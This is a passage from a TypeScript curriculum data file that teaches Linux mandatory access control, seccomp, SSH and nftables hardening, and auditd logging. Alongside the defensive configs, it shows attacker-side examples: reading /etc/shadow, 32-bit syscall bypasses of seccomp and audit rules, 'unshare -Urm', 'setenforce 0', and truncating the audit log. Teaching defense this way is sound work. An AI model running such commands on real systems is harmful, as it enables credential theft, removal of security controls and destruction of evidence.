import type { Technique } from "@/types/curriculum";

export const stage5Techniques: Technique[] = [
  {
    id: 68,
    slug: "68-linux-mac-selinux-apparmor-seccomp",
    stageId: 5,
    title: "Linux Mandatory Access Control (SELinux / AppArmor) & seccomp",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "Kernel rules keep each Linux process to approved files, network access, and syscalls. Then post-exploitation remote code execution (RCE) cannot gain kernel privileges or reach other hosts.",
    mentalModel:
      "Discretionary Access Control (DAC) in standard Linux grants permissions by user and group only. An attacker who compromises a web worker or root daemon takes all of that user's access. SELinux and AppArmor add Mandatory Access Control (MAC) checks in Linux Security Modules (LSM) hooks. A process cannot bypass these checks. seccomp-bpf allows only listed syscalls. This cuts the blast radius in user space and in the kernel.",
    instantExamples: {
      small:
        "A confined `httpd_t` process running as root tries `cat /etc/shadow` (`shadow_t`) -> kernel LSM returns `EACCES` because no `allow httpd_t shadow_t:file read;` rule exists.",
      tricky:
        "A seccomp allowlist that omits `seccomp_data.arch` verification lets an x86_64 process invoke 32-bit `int 0x80` syscall `11` (`execve`) when the filter only blocked 64-bit syscall `59`.",
    },
    standards: [
      "CIS Distribution Independent Linux Benchmark",
      "NIST SP 800-190 (Container Security)",
      "CWE-250 (Execution with Unnecessary Privileges)",
      "OWASP ASVS 5.0 V13 (Configuration)",
      "MITRE ATT&CK T1068 (Exploitation for Privilege Escalation) / T1611 (Escape to Host)",
    ],
    subtopics: [
      {
        title: "SELinux Type Enforcement & MCS Container Isolation",
        explanation:
          "SELinux labels every process (domain) and kernel object (type) with security contexts, denying all interactions lacking an explicit allow rule even when the process runs as UID 0. Multi-Category Security (MCS) assigns unique category pairs (such as s0:c123,c456) to each container so a breakout from one container cannot read volumes labeled for another.",
        keyMechanism:
          "LSM hooks validate (subject_domain, target_type, object_class, permission) against compiled kernel policy before VFS or socket operations proceed.",
        example:
          "Container A runs as `container_t:s0:c101,c202` and Container B mounts a volume labeled `container_file_t:s0:c303,c404`; even if Container A escapes chroot as UID `0`, MCS denies `openat` because the category pairs do not match.",
      },
      {
        title: "AppArmor Path Profiles & Complain-to-Enforce Rollout",
        explanation:
          "AppArmor attaches confinement profiles directly to executable paths rather than filesystem extended attributes, simplifying deployment on Debian, Ubuntu, and container runtimes. Engineers record benign runtime needs in complain mode before switching profiles to enforce mode.",
        keyMechanism:
          "Path-based rules mediate file read/write/mmap(PROT_EXEC), capabilities, and socket families using aa-complain, aa-logprof, and aa-enforce.",
        example:
          "Run `aa-complain /usr/sbin/nginx`, replay staging traffic, run `aa-logprof` to approve `/var/cache/nginx/** rw`, then run `aa-enforce /usr/sbin/nginx` so an injected `/tmp/payload` `execve` hits `DENIED`.",
      },
      {
        title: "seccomp-bpf Syscall Allowlisting",
        explanation:
          "Secure Computing Mode with Berkeley Packet Filters (seccomp-bpf) evaluates the syscall number, the architecture, and scalar register arguments at kernel entry, returning an errno (usually EPERM) or killing the thread with SIGSYS for unapproved calls. Blocking risky syscalls like `bpf`, `ptrace`, `keyctl`, `kexec_load`, and `unshare` removes entire classes of kernel exploits. Scalar argument checks can also restrict `socket()` to AF_INET, AF_INET6, and AF_UNIX, which closes the AF_NETLINK (nf_tables) and AF_PACKET paths used by many local privilege escalations.",
        keyMechanism:
          "The filter is installed with `seccomp(SECCOMP_SET_MODE_FILTER)` after `PR_SET_NO_NEW_PRIVS` and runs on every syscall against `struct seccomp_data` (`nr`, `arch`, `args[6]`). The Docker/containerd RuntimeDefault profile is default-deny: it allows about 300+ calls and blocks about 40+ (such as `kexec_load`, `add_key`, `keyctl`, `open_by_handle_at`, and `mount`/`unshare`/`bpf` unless the container holds CAP_SYS_ADMIN).",
        example:
          "Adding an argument rule allowing `socket(AF_INET, ...)` (`a0=2`) while default-denying all other domains makes `socket(AF_NETLINK, SOCK_RAW, 0)` (`a0=16`) fail immediately with `EPERM`, blocking `nf_tables` kernel exploits.",
      },
      {
        title: "Landlock LSM for Unprivileged Process Self-Sandboxing",
        explanation:
          "Landlock enables any unprivileged process (without root or CAP_SYS_ADMIN) to restrict its own future filesystem and TCP port access before processing untrusted input. Unlike seccomp, Landlock inspects resolved kernel inode and network objects directly, avoiding pointer-dereference races.",
        keyMechanism:
          "Processes call `landlock_create_ruleset`, `landlock_add_rule`, and `landlock_restrict_self` after setting `PR_SET_NO_NEW_PRIVS`. Filesystem rules exist since kernel 5.13; TCP bind/connect port rules need Landlock ABI v4 (kernel 6.7+), so probe the ABI version and degrade safely.",
        example:
          "Before parsing an untrusted PDF, a non-root worker calls `landlock_restrict_self()` allowing `LANDLOCK_ACCESS_FS_READ_FILE` only on `/var/spool/pdfs`; later RCE calling `openat(\"/etc/passwd\")` fails with `EACCES` without needing `CAP_SYS_ADMIN`.",
      },
      {
        title: "Wiring MAC and seccomp into Docker and Kubernetes",
        explanation:
          "Container runtimes apply these controls per workload. Docker uses `--security-opt seccomp=<file>`, `apparmor=<profile>`, and `label=type:<type>`. Kubernetes uses `securityContext.seccompProfile` (`RuntimeDefault` or `Localhost`), `securityContext.appArmorProfile` (a first-class field since v1.30, replacing the old annotation), and `seLinuxOptions`. Without explicit settings, Kubernetes runs pods as `Unconfined` for seccomp unless the kubelet `--seccomp-default` flag is enabled.",
        keyMechanism:
          "The kubelet passes the profile to containerd or CRI-O, and runc loads the seccomp filter and switches the AppArmor or SELinux label just before it calls `execve` on the container entrypoint.",
        example:
          "Setting `securityContext.seccompProfile.type: RuntimeDefault` and `securityContext.appArmorProfile.type: Localhost` (`localhostProfile: k8s-pdf-worker`) makes `runc` load both profiles right before `execve` of the container entrypoint.",
      },
    ],
    practicalExample: {
      title: "Restricting Container Syscalls with OCI seccomp-bpf Allowlists",
      scenario:
        "An internet-facing PDF conversion microservice runs inside Docker or Kubernetes. With an incomplete default-allow denylist, an RCE exploit inside the parser can call `unshare(CLONE_NEWUSER)`, open an AF_NETLINK socket to reach nf_tables, or call `io_uring_setup` and `bpf` to reach kernel memory corruption bugs.",
      vulnerableOrAttack: {
        language: "json",
        filename: "seccomp-insecure-denylist.json",
        code: `{
  "defaultAction": "SCMP_ACT_ALLOW",
  "architectures": ["SCMP_ARCH_X86_64"],
  "syscalls": [
    {
      "names": ["reboot", "kexec_load"],
      "action": "SCMP_ACT_ERRNO"
    }
  ]
}`,
        annotation:
          "Default-allow seccomp profiles leave high-risk syscalls (unshare, bpf, ptrace, keyctl, io_uring_setup, mount) open to any compromised worker process.",
      },
      hardenedOrDefense: {
        language: "json",
        filename: "seccomp-hardened-allowlist.json",
        code: `{
  "defaultAction": "SCMP_ACT_ERRNO",
  "defaultErrnoRet": 1,
  "architectures": ["SCMP_ARCH_X86_64"],
  "syscalls": [
    {
      "names": [
        "read", "write", "pread64", "pwrite64", "readv", "writev", "close",
        "openat", "newfstatat", "fstat", "lseek", "getdents64", "fcntl",
        "mmap", "mprotect", "munmap", "brk", "madvise", "futex",
        "rt_sigaction", "rt_sigprocmask", "rt_sigreturn", "sigaltstack",
        "set_robust_list", "set_tid_address", "rseq", "gettid", "getpid",
        "execve", "arch_prctl", "prlimit64", "getrandom", "uname",
        "epoll_create1", "epoll_ctl", "epoll_pwait", "nanosleep", "clock_gettime",
        "bind", "listen", "accept4", "connect", "sendto", "recvfrom",
        "setsockopt", "getsockopt", "getsockname", "getpeername", "shutdown",
        "exit", "exit_group"
      ],
      "action": "SCMP_ACT_ALLOW"
    },
    {
      "names": ["clone"],
      "action": "SCMP_ACT_ALLOW",
      "args": [{ "index": 0, "value": 2114060288, "valueTwo": 0, "op": "SCMP_CMP_MASKED_EQ" }]
    },
    {
      "names": ["clone3"],
      "action": "SCMP_ACT_ERRNO",
      "errnoRet": 38
    },
    { "names": ["socket"], "action": "SCMP_ACT_ALLOW", "args": [{ "index": 0, "value": 1, "op": "SCMP_CMP_EQ" }] },
    { "names": ["socket"], "action": "SCMP_ACT_ALLOW", "args": [{ "index": 0, "value": 2, "op": "SCMP_CMP_EQ" }] },
    { "names": ["socket"], "action": "SCMP_ACT_ALLOW", "args": [{ "index": 0, "value": 10, "op": "SCMP_CMP_EQ" }] }
  ]
}`,
        annotation:
          "Default-deny allowlist returns EPERM for every unlisted syscall, so `unshare`, `setns`, `mount`, `ptrace`, `bpf`, `keyctl`, `io_uring_setup`, and `memfd_create` fail by omission. `clone` is allowed only when no CLONE_NEW* namespace bit (mask 0x7E020000) is set, and `clone3` returns ENOSYS so glibc falls back to the filterable `clone`. `socket` is allowed only for AF_UNIX (1), AF_INET (2), and AF_INET6 (10), which blocks AF_NETLINK (16) and AF_PACKET (17). `execve` must stay allowed because runc loads the filter before it execs the entrypoint.",
      },
      walkthrough: [
        "Replace default-allow (SCMP_ACT_ALLOW) profiles with default-deny (SCMP_ACT_ERRNO) so newly introduced Linux kernel syscalls are blocked automatically.",
        "Profile the application under full integration tests (using strace or Inspektor Gadget seccomp-advisor) to build the minimal runtime syscall set.",
        "Pair the seccomp allowlist with an enforcing AppArmor profile or the SELinux `container_t` domain (named `svirt_lxc_net_t` in older policies) so allowed `openat` and `connect` calls stay confined to approved paths and sockets.",
        "Turn on kubelet `--seccomp-default` (or set `seccompProfile.type: RuntimeDefault` everywhere) and ship `Localhost` profiles for high-risk workloads. Because `execve` must remain allowed for container start, block post-start execution of other binaries with AppArmor/SELinux exec rules or an in-process seccomp filter installed after initialization.",
      ],
    },
    caveats: [
      {
        title: "SELinux Permissive or AppArmor Complain Mode Leaves Zero Enforcement",
        detail:
          "Administrators frequently set SELinux to permissive (setenforce 0) during debugging and forget to revert it, or ship Kubernetes nodes without AppArmor loaded in the kernel; audits must check live kernel enforcement status, not just config files.",
        example:
          "`/etc/selinux/config` still says `SELINUX=enforcing`, yet `getenforce` returns `Permissive` weeks after an engineer ran `setenforce 0` during an incident and never rebooted or ran `setenforce 1`.",
      },
      {
        title: "32-Bit Compat Syscall ABI Confusion on x86_64",
        detail:
          "If a hand-written seccomp-bpf filter only checks x86_64 syscall numbers without validating `seccomp_data.arch` (AUDIT_ARCH_X86_64), an attacker can invoke 32-bit `int 0x80` syscalls whose numbers map to different kernel calls. x32 ABI calls share AUDIT_ARCH_X86_64 but set bit 0x40000000 in the number, so filters must also reject that bit. libseccomp and OCI runtimes handle both when `architectures` is set correctly.",
        example:
          "A custom BPF filter denies syscall `59` (`execve` on x86_64), so an exploit invokes `int 0x80` with `eax=11` (32-bit `execve`) or sets the x32 bit `0x40000000 | 59` and bypasses the rule.",
      },
      {
        title: "Kubernetes Pods Run Unconfined Unless You Opt In",
        detail:
          "Docker applies its default seccomp profile, but Kubernetes historically ran pods with seccomp `Unconfined` and only applies RuntimeDefault when the pod sets it or the kubelet has `--seccomp-default` enabled. Teams that migrate from Docker to Kubernetes often lose seccomp silently. The Restricted Pod Security Standard requires an explicit RuntimeDefault or Localhost profile.",
        example:
          "Moving an API from `docker run` (which applies `RuntimeDefault`) to an EKS node without `--seccomp-default` leaves `Seccomp: 0` in `/proc/1/status` until `seccompProfile.type: RuntimeDefault` is set on the pod.",
      },
      {
        title: "AppArmor Profiles Must Exist on Every Node Before Scheduling",
        detail:
          "A pod that references a `Localhost` AppArmor or seccomp profile fails to start on any node where the profile is not loaded. Distribute profiles with a DaemonSet (for example the Security Profiles Operator) and gate rollout on profile presence, or a node-pool upgrade becomes an outage.",
        example:
          "An autoscaler adds a fresh node missing `/etc/apparmor.d/k8s-pdf-worker`, and every newly scheduled pod referencing `localhostProfile: k8s-pdf-worker` stalls in `Blocked` / `CreateContainerError`.",
      },
    ],
    edgeCases: [
      {
        title: "seccomp Argument Inspection Limits (TOCTOU) vs. Landlock/LSM",
        scenario:
          "Developers sometimes try to use seccomp-bpf to allow openat() only on specific file paths, but seccomp-bpf cannot safely dereference user-space pointer arguments because another thread can overwrite the string buffer between the BPF check and the kernel copy_from_user() call.",
        mitigation:
          "Never rely on seccomp-bpf for path or payload inspection; inspect only scalar register arguments (such as socket domain AF_INET vs AF_NETLINK) in seccomp and delegate all path/inode rules to SELinux, AppArmor, or Landlock LSM.",
        example:
          "Thread 1 calls `openat(AT_FDCWD, buf, O_RDONLY)` with `buf=\"/app/ok.txt\"`; after a user-space `SECCOMP_RET_USER_NOTIF` check approves `buf`, Thread 2 overwrites `buf` to `\"/etc/shadow\"` before the kernel reads it.",
      },
      {
        title: "Unprivileged User Namespaces (CLONE_NEWUSER) Bypassing Capability Drops",
        scenario:
          "Even when all Linux capabilities are dropped, an application allowed to call unshare(CLONE_NEWUSER) can create a new user namespace where it holds full virtual CAP_SYS_ADMIN and trigger kernel vulnerabilities inside network namespaces or nf_tables.",
        mitigation:
          "Deny unshare, setns, and clone with CLONE_NEWUSER in the seccomp profile, and enable Ubuntu/kernel AppArmor unprivileged_userns restrictions on host nodes.",
        example:
          "Inside a pod with `capabilities.drop: [\"ALL\"]`, running `unshare -Urm` (`CLONE_NEWUSER`) grants virtual `CapEff: 000001ffffffffff` inside the child namespace, unlocking `nf_tables` `netlink` bugs.",
      },
      {
        title: "Missing Error-Path Syscalls Causing Crash Loops in Production",
        scenario:
          "A seccomp allowlist generated solely from happy-path unit tests omits syscalls needed only during DNS fallback, TLS certificate reload, or graceful OOM handling, causing SIGSYS crashes under rare production load.",
        mitigation:
          "Roll out new profiles using SCMP_ACT_LOG first to collect missing syscalls from staging chaos tests, and prefer SCMP_ACT_ERRNO over SCMP_ACT_KILL_PROCESS where graceful error handling is desired.",
        example:
          "A happy-path seccomp allowlist omits `sendto` over TCP fallback (`socket` + `connect`) for DNS >512 bytes; when an upstream TXT record grows, the worker receives `SIGSYS` and enters `CrashLoopBackOff`.",
      },
    ],
    detection: [
      {
        source: "Linux audit log (auditd) / kernel ring buffer",
        signal:
          "SELinux `type=AVC ... denied` or AppArmor `apparmor=\"DENIED\"` records for a confined service, especially `comm=sh`, `execute` on `/tmp` or `/dev/shm`, or `name_connect` to unexpected ports. A burst from one container right after deploy is usually a missing rule; a burst on a stable release is a likely exploit attempt.",
        example:
          "`type=AVC msg=audit(1730001204.11:482): avc: denied { execute } for pid=4192 comm=\"pdf-worker\" name=\"sh\" scontext=system_u:system_r:container_t:s0:c101,c202 tcontext=system_u:object_r:bin_t:s0 tclass=file permissive=0`.",
      },
      {
        source: "Kernel audit SECCOMP records (type=1326) and Falco / Tetragon",
        signal:
          "Records with `syscall=272` (unshare), `321` (bpf), `250` (keyctl), or `syscall=41 a0=10` (socket AF_NETLINK) from an application workload. ERRNO denials are silent by default, so run a parallel canary with SCMP_ACT_LOG or use an eBPF sensor to see blocked calls.",
        example:
          "`type=SECCOMP msg=audit(1730001210.55:489): auid=4294967295 uid=65532 comm=\"python3\" sig=0 arch=c000003e syscall=272 compat=0 ip=0x7f9a1c code=0x7ffc0000` (`SCMP_ACT_LOG` on `unshare`).",
      },
      {
        source: "Configuration drift scanners (OpenSCAP, Kubescape, kube-bench, config management)",
        signal:
          "`getenforce` returns Permissive, `aa-status` shows profiles in complain mode, `/sys/module/apparmor/parameters/enabled` is `N`, or pods appear with `seccompProfile: Unconfined` or no profile. False positive: a documented, time-boxed debug window.",
        example:
          "Kubescape reports `Control C-0055 FAILED: pod payments/pdf-worker has spec.securityContext.seccompProfile=nil (Unconfined)` while host check returns `getenforce -> Permissive`.",
      },
      {
        source: "EDR process telemetry",
        signal:
          "Execution of `setenforce 0`, `aa-disable`, `aa-complain`, `apparmor_parser -R`, or edits to `/etc/selinux/config` outside a change ticket. These are direct attempts to remove the control (ATT&CK T1562.001).",
        example:
          "EDR process event logs `uid=0 parent=bash cmdline=\"setenforce 0\"` followed 4 seconds later by `cmdline=\"apparmor_parser -R /etc/apparmor.d/usr.sbin.nginx\"` outside any change ticket.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Trace a minimal Go or Python HTTP worker with Inspektor Gadget or strace, generate a custom default-deny seccomp-bpf profile excluding execve and unshare, attach an AppArmor profile in complain then enforce mode, and verify that an injected reverse-shell payload fails at the kernel boundary.",
      tools: ["audit2allow", "aa-logprof", "Inspektor Gadget", "strace"],
      verificationSteps: [
        "Run sestatus or aa-status on the host and confirm enforcing mode is active for the target daemon or container runtime.",
        "Inspect /proc/<pid>/status for Seccomp: 2 (filter mode) and NoNewPrivs: 1.",
        "Attempt unshare -Ur or a /etc/shadow read from inside the confined workload and confirm EPERM/EACCES denial appears in audit/dmesg logs.",
        "Run `python3 -c 'import socket; socket.socket(16, 3, 0)'` (AF_NETLINK) in a container started with the default-allow profile, where it succeeds, then with the hardened profile, where it fails with `PermissionError: [Errno 1]`. This proves the argument filter closes the gap.",
      ],
    },
    relatedIds: [69, 75, 76, 78],
  },
  {
    id: 69,
    slug: "69-linux-server-hardening-auditd",
    stageId: 5,
    title: "Linux Server Hardening & auditd Instrumentation",
    type: "Defensive",
    difficulty: "Foundation",
    summary:
      "Run few network services. Use SSH login that requires cryptographic keys. Set nftables to deny all traffic by default. Set secure kernel sysctls. Turn on auditd logging that attackers cannot erase. This supports CIS compliance.",
    mentalModel:
      "Default Linux installs favor easy setup: password SSH login, many listening daemons, open sysctl defaults, and little kernel logging. Hardening removes listeners and credential paths before attackers connect. The Linux audit daemon (auditd) records file reads, sudo use, and module loads. Attackers cannot easily remove this record.",
    instantExamples: {
      small:
        "Adding `PasswordAuthentication no` in `/etc/ssh/sshd_config.d/10-hardening.conf` and `policy drop` in `table inet filter` immediately turns password SSH probes into `Permission denied (publickey)` and drops scans on both IPv4 and IPv6.",
      tricky:
        "Saving `PasswordAuthentication no` in `/etc/ssh/sshd_config.d/99-hardening.conf` silently fails on Ubuntu cloud images because `50-cloud-init.conf` is parsed earlier and OpenSSH keeps the first value it reads.",
    },
    standards: [
      "CIS Linux Benchmarks (RHEL / Ubuntu / Debian)",
      "CIS Controls v8.1 Control 4 & Control 8",
      "MITRE ATT&CK T1070 / T1098 / T1548",
      "MITRE D3FEND D3-OSAR (OS Auditing)",
    ],
    subtopics: [
      {
        title: "SSH Cryptographic Authentication & Session Lockdown",
        explanation:
          "Disable root login, password authentication, keyboard-interactive fallback, and X11/agent forwarding in sshd_config. Enforce Ed25519 or hardware-backed FIDO2 (sk-ssh-ed25519) keys alongside strict AllowUsers/AllowGroups scoping and short LoginGraceTime.",
        keyMechanism:
          "sshd verifies asymmetric public-key signatures over session transcripts without ever transmitting reusable secrets across the wire.",
        example:
          "Configuring `AuthenticationMethods publickey`, `PermitRootLogin no`, and `AllowAgentForwarding no` ensures a compromised downstream bastion cannot hijack your forwarded `SSH_AUTH_SOCK` to pivot back to production.",
      },
      {
        title: "Host Firewalling with Default-Deny nftables",
        explanation:
          "Replace legacy per-protocol iptables scripts with unified inet-family nftables policies that drop unexpected inbound and outbound traffic across both IPv4 and IPv6 atomically. Explicit egress allowlists block reverse shells and unapproved C2 destinations.",
        keyMechanism:
          "Atomic netfilter table swaps (nft -f) apply stateful conntrack established/related rules across ip and ip6 simultaneously.",
        example:
          "Running `nft -f /etc/nftables.conf` swaps `table inet filter` in one kernel transaction, enforcing `tcp dport 22 accept` and outbound port `443` only across both IPv4 and IPv6 with zero unguarded gap.",
      },
      {
        title: "Kernel Sysctl Hardening & Package Minimization",
        explanation:
          "Remove compilers, netcat, telnet, and unused network daemons (rpcbind, avahi, cups) from production servers and disable unneeded systemd units. Tune sysctl parameters to enforce full ASLR (`kernel.randomize_va_space=2`), restrict ptrace (`kernel.yama.ptrace_scope=2`), hide kernel pointers (`kernel.kptr_restrict=2`), restrict `dmesg` (`kernel.dmesg_restrict=1`), and block unprivileged BPF (`kernel.unprivileged_bpf_disabled=1`).",
        keyMechanism:
          "Kernel runtime tunables close information-disclosure and process-injection primitives without requiring kernel recompilation.",
        example:
          "Setting `kernel.yama.ptrace_scope = 2` and `kernel.unprivileged_bpf_disabled = 1` blocks a compromised web user from attaching `gdb`/`ptrace` to sibling processes or loading unprivileged eBPF programs.",
      },
      {
        title: "auditd Immutable Rules & OpenSCAP Compliance Verification",
        explanation:
          "Configure auditd rules to log reads/writes to /etc/shadow, sudoers edits, kernel module loads (init_module), and privileged execve invocations, then lock rules with -e 2 until reboot. Automate drift verification with OpenSCAP against official CIS SCAP profiles.",
        keyMechanism:
          "Kernel audit subsystem emits structured SYSCALL/PATH records tagged with auid (original login UID) that persists across su/sudo transitions.",
        example:
          "With `-a always,exit -F arch=b64 -S execve -F euid=0 -F auid>=1000 -F auid!=unset -k root_cmd_audit` and `-e 2`, running `sudo cat /etc/shadow` logs `auid=1001 uid=0`, and `auditctl -D` returns `Operation not permitted`.",
      },
      {
        title: "journald Persistence, Sealing & Off-Host Forwarding",
        explanation:
          "journald keeps logs in volatile `/run/log/journal` on some distributions, so a reboot erases evidence. Set `Storage=persistent`, cap disk use with `SystemMaxUse`, enable Forward Secure Sealing (`journalctl --setup-keys`, `Seal=yes`) for tamper evidence, and ship both journald and `/var/log/audit/audit.log` off-host with `systemd-journal-upload`, rsyslog over TLS, or an agent such as Auditbeat or Fluent Bit.",
        keyMechanism:
          "FSS chains HMAC seals over journal epochs with a key that rotates forward, so `journalctl --verify` detects edits made after a seal even by root; only off-host copies prevent deletion.",
        example:
          "After `journalctl --setup-keys` and `Seal=yes`, even a root attacker who edits `/var/log/journal/*/*.journal` trips `FAIL: Entry ... corrupted` during `journalctl --verify --verify-key=<key>`.",
      },
    ],
    practicalExample: {
      title: "Hardening SSH, nftables, and Immutable auditd Rules",
      scenario:
        "A freshly provisioned Ubuntu/RHEL bastion host boots with password SSH enabled, no IPv6 firewall rules, and zero syscall auditing on credential files or privilege changes.",
      vulnerableOrAttack: {
        language: "bash",
        filename: "baseline-insecure.sh",
        code: `# /etc/ssh/sshd_config defaults allow brute force and pivoting
PermitRootLogin prohibit-password
PasswordAuthentication yes
AllowAgentForwarding yes

# iptables only covers IPv4, leaving IPv6 completely open
iptables -A INPUT -p tcp --dport 22 -j ACCEPT

# No auditd watches on /etc/shadow, /etc/sudoers, or execve`,
        annotation:
          "Password auth enables credential stuffing, agent forwarding exposes SSH sockets to compromised jump targets, and IPv4-only rules leave IPv6 unfiltered.",
      },
      hardenedOrDefense: {
        language: "bash",
        filename: "hardened-host-setup.sh",
        code: `#!/usr/bin/env bash
set -euo pipefail

# 1. SSH: OpenSSH keeps the FIRST value it reads, so this file must sort before 50-cloud-init.conf
cat > /etc/ssh/sshd_config.d/10-hardening.conf <<'EOF'
PermitRootLogin no
PasswordAuthentication no
KbdInteractiveAuthentication no
PubkeyAuthentication yes
AuthenticationMethods publickey
AllowAgentForwarding no
X11Forwarding no
AllowGroups ssh-operators
LoginGraceTime 30
MaxAuthTries 3
EOF
sshd -t && systemctl reload ssh 2>/dev/null || systemctl reload sshd

# 2. Persistent, atomic dual-stack nftables policy (ICMPv6 kept for neighbor discovery)
cat > /etc/nftables.conf <<'EOF'
flush ruleset
table inet filter {
  chain input {
    type filter hook input priority 0; policy drop;
    iif "lo" accept
    ct state established,related accept
    meta l4proto { icmp, ipv6-icmp } accept
    tcp dport 22 ct state new limit rate 10/minute accept
    log prefix "nft-in-drop " counter
  }
  chain output {
    type filter hook output priority 0; policy drop;
    oif "lo" accept
    ct state established,related accept
    meta l4proto { icmp, ipv6-icmp } accept
    udp dport { 53, 123 } accept
    tcp dport { 53, 443 } accept
    log prefix "nft-out-drop " counter
  }
}
EOF
nft -c -f /etc/nftables.conf && nft -f /etc/nftables.conf
systemctl enable --now nftables

# 3. Kernel sysctls and package minimization
cat > /etc/sysctl.d/90-hardening.conf <<'EOF'
kernel.randomize_va_space = 2
kernel.yama.ptrace_scope = 2
kernel.kptr_restrict = 2
kernel.dmesg_restrict = 1
kernel.unprivileged_bpf_disabled = 1
net.ipv4.conf.all.accept_redirects = 0
net.ipv6.conf.all.accept_redirects = 0
EOF
sysctl --system
apt-get purge -y telnet netcat-openbsd gcc rpcbind avahi-daemon || true

# 4. auditd: b64 AND b32 rules (32-bit syscalls bypass b64-only rules), then lock
cat > /etc/audit/rules.d/99-security.rules <<'EOF'
-b 8192
-f 1
-w /etc/shadow -p wa -k identity_tamper
-w /etc/sudoers -p wa -k priv_esc_config
-w /etc/sudoers.d/ -p wa -k priv_esc_config
-a always,exit -F arch=b64 -S execve -F euid=0 -F auid>=1000 -F auid!=unset -k root_cmd_audit
-a always,exit -F arch=b32 -S execve -F euid=0 -F auid>=1000 -F auid!=unset -k root_cmd_audit
-a always,exit -F arch=b64 -S init_module,finit_module,delete_module -k kernel_modules
-e 2
EOF
augenrules --load`,
        annotation:
          "Enforces key-only SSH in a drop-in that wins first-match ordering, a persistent atomic IPv4+IPv6 default-deny nftables policy with ICMPv6 and logged drops, kernel sysctl hardening, removal of attacker tooling, and immutable (-e 2) auditd rules for both 64-bit and 32-bit syscall ABIs tied to the original login auid.",
      },
      walkthrough: [
        "Lock sshd_config to key-only authentication with forwarding disabled and validate syntax via sshd -t before reloading sshd.",
        "Load an atomic table inet filter in nftables so both IPv4 and IPv6 traffic hit default-drop policies with explicit egress allowlists.",
        "Deploy auditd watches for identity/sudoers changes and root execve calls from human sessions (auid>=1000), finishing with -e 2 to block runtime tampering.",
        "Forward /var/log/audit/audit.log immediately to a remote SIEM via syslog/Beats so local log deletion cannot blind defenders.",
      ],
    },
    caveats: [
      {
        title: "Forgetting Remote Log Forwarding Makes Local auditd Erasable",
        detail:
          "If an attacker gains root, they can stop forwarding or truncate local files before reboot even with -e 2 active; always stream auditd and journald telemetry off-host in real time.",
        example:
          "A root attacker cannot flush `-e 2` rules, so they run `truncate -s 0 /var/log/audit/audit.log` and erase local evidence because rsyslog/Auditbeat off-host streaming was never configured.",
      },
      {
        title: "Excessive execve Auditing Causes High CPU & Dropped Backlog Events",
        detail:
          "Auditing every execve syscall across busy build or container nodes floods the audit ring buffer; scope execve rules to euid=0 and human login auid ranges, and increase -b backlog buffers.",
        example:
          "An unscoped `-a always,exit -F arch=b64 -S execve` rule on a Jenkins build host fires 10,000 compiler forks per minute, causing `auditctl -s` to show `lost 48210` and silently drop real intrusion logs.",
      },
      {
        title: "OpenSSH Uses the First Value It Reads",
        detail:
          "sshd keeps the first occurrence of most keywords. Ubuntu includes `/etc/ssh/sshd_config.d/*.conf` at the top of `sshd_config`, and cloud images may ship `50-cloud-init.conf` with `PasswordAuthentication yes`. A hardening file named `99-*.conf` therefore loses silently. Name it `10-*.conf` and always confirm the effective value with `sshd -T`.",
        example:
          "`sshd -T | grep passwordauthentication` still outputs `passwordauthentication yes` because `/etc/ssh/sshd_config.d/50-cloud-init.conf` overrides `/etc/ssh/sshd_config.d/99-cis.conf`.",
      },
      {
        title: "auditd Failure Mode Choice (-f) Trades Availability for Evidence",
        detail:
          "`-f 2` panics the kernel when audit records cannot be written, which an attacker can trigger as a denial of service by filling the backlog. Most fleets use `-f 1` (printk) plus alerting on the `lost` counter from `auditctl -s`, and reserve `-f 2` for high-assurance systems.",
        example:
          "Setting `-f 2` on a public web host lets a flood of triggered audit events fill `-b 8192` and crash the server with `Kernel panic - not syncing: audit: backlog limit exceeded`.",
      },
    ],
    edgeCases: [
      {
        title: "nftables Dual-Stack IPv6 Leak & Non-Atomic Flush Windows",
        scenario:
          "Teams using legacy iptables scripts forget ip6tables, leaving SSH or internal admin ports exposed over IPv6, or run sequential flush commands that briefly expose all ports during reload.",
        mitigation:
          "Use nftables inet tables loaded atomically via nft -f so IPv4 and IPv6 share one policy with zero reload race window.",
        example:
          "A legacy script runs `iptables -P INPUT DROP` without `ip6tables`, so `nmap -6 -p 9100 <host-ipv6>` connects straight to an internal Prometheus exporter over IPv6.",
      },
      {
        title: "auditd -e 2 Immutability Blocking Emergency Rule Tuning",
        scenario:
          "Setting -e 2 locks the kernel audit configuration until a full system reboot; a typo or noisy watch rule cannot be adjusted live in production.",
        mitigation:
          "Test rules in staging without `-e 2` (load with `augenrules --load`, inspect `auditctl -l`, and watch `auditctl -s` for `lost` events under load), then add `-e 2` to the golden image. Note that `augenrules --check` only reports whether rules need regenerating; it does not validate rule logic.",
        example:
          "Pushing a typo'd `-w /var/log -p rwxa` rule alongside `-e 2` causes an infinite audit feedback loop that cannot be cleared with `auditctl -D` until the server is rebooted.",
      },
      {
        title: "SSH Match Directive Swallowing Subsequent Global Settings",
        scenario:
          "Appending global options like AuthenticationMethods publickey at the bottom of sshd_config after a Match User or Match Address block restricts those options only to that Match stanza.",
        mitigation:
          "Place drop-in files numerically early (/etc/ssh/sshd_config.d/10-global.conf) before any Match blocks and verify with sshd -T.",
        example:
          "Appending `PasswordAuthentication no` after `Match User sftp-backup` at the bottom of `/etc/ssh/sshd_config` disables passwords only for `sftp-backup` while leaving all other users open to password login.",
      },
      {
        title: "32-Bit Syscall ABI Evading 64-Bit-Only Audit Rules",
        scenario:
          "An audit rule written only for `arch=b64` does not match a 32-bit `execve` issued through `int 0x80` on an x86_64 host, because the 32-bit ABI uses different syscall numbers. Attackers with a static 32-bit binary can run privileged commands without a `root_cmd_audit` record.",
        mitigation:
          "Write every syscall rule twice (`-F arch=b64` and `-F arch=b32`), or disable IA-32 emulation where unused (`ia32_emulation=0` boot parameter on kernels 6.7+).",
        example:
          "Running a static 32-bit `i386` binary (`gcc -m32`) as root executes `int 0x80` (`execve`, syscall `11`) with zero `root_cmd_audit` log entries when only `-F arch=b64` rules are loaded.",
      },
    ],
    detection: [
      {
        source: "auditd records via SIEM (Auditbeat, Laurel, ausearch)",
        signal:
          "Key `identity_tamper` or `priv_esc_config` writes outside a change window, and `root_cmd_audit` records where a human auid runs shells, `useradd`, `chattr`, or `insmod`. False positive: configuration management runs; allowlist the automation auid and alert on everything else.",
        example:
          "`type=SYSCALL msg=audit(1730002100.22:912): arch=c000003e syscall=59 success=yes auid=1004 uid=0 euid=0 comm=\"useradd\" exe=\"/usr/sbin/useradd\" key=\"root_cmd_audit\"`.",
      },
      {
